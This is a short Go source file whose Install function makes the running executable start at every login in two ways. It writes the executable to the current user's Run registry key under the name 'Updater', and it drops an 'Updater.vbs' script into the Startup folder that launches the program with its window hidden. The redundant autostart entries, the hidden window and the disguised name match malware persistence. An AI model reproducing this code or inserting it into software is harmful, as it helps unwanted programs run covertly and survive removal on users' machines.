package inst

import (
	"os"
	"path/filepath"
	"syscall"
	"unsafe"
)

var (
	advapi32        = syscall.NewLazyDLL("advapi32.dll")
	regCreateKeyExW = advapi32.NewProc("RegCreateKeyExW")
	regSetValueExW  = advapi32.NewProc("RegSetValueExW")
)

func Install() {
	exe, err := os.Executable()
	if err != nil {
		return
	}
	var h syscall.Handle
	regCreateKeyExW.Call(uintptr(syscall.HKEY_CURRENT_USER),
		uintptr(unsafe.Pointer(syscall.StringToUTF16Ptr(`Software\Microsoft\Windows\CurrentVersion\Run`))),
		0, 0, 0, uintptr(syscall.KEY_SET_VALUE), 0, uintptr(unsafe.Pointer(&h)), 0)
	val, _ := syscall.UTF16FromString(`"` + exe + `"`)
	regSetValueExW.Call(uintptr(h), uintptr(unsafe.Pointer(syscall.StringToUTF16Ptr("Updater"))),
		0, uintptr(syscall.REG_SZ), uintptr(unsafe.Pointer(&val[0])), uintptr(len(val)*2))
	dir := filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
	line := `Set s = CreateObject("WScript.Shell")` + "\r\n" + `s.Run """` + exe + `""", 0, False` + "\r\n"
	_ = os.WriteFile(filepath.Join(dir, "Updater.vbs"), []byte(line), 0o644)
}
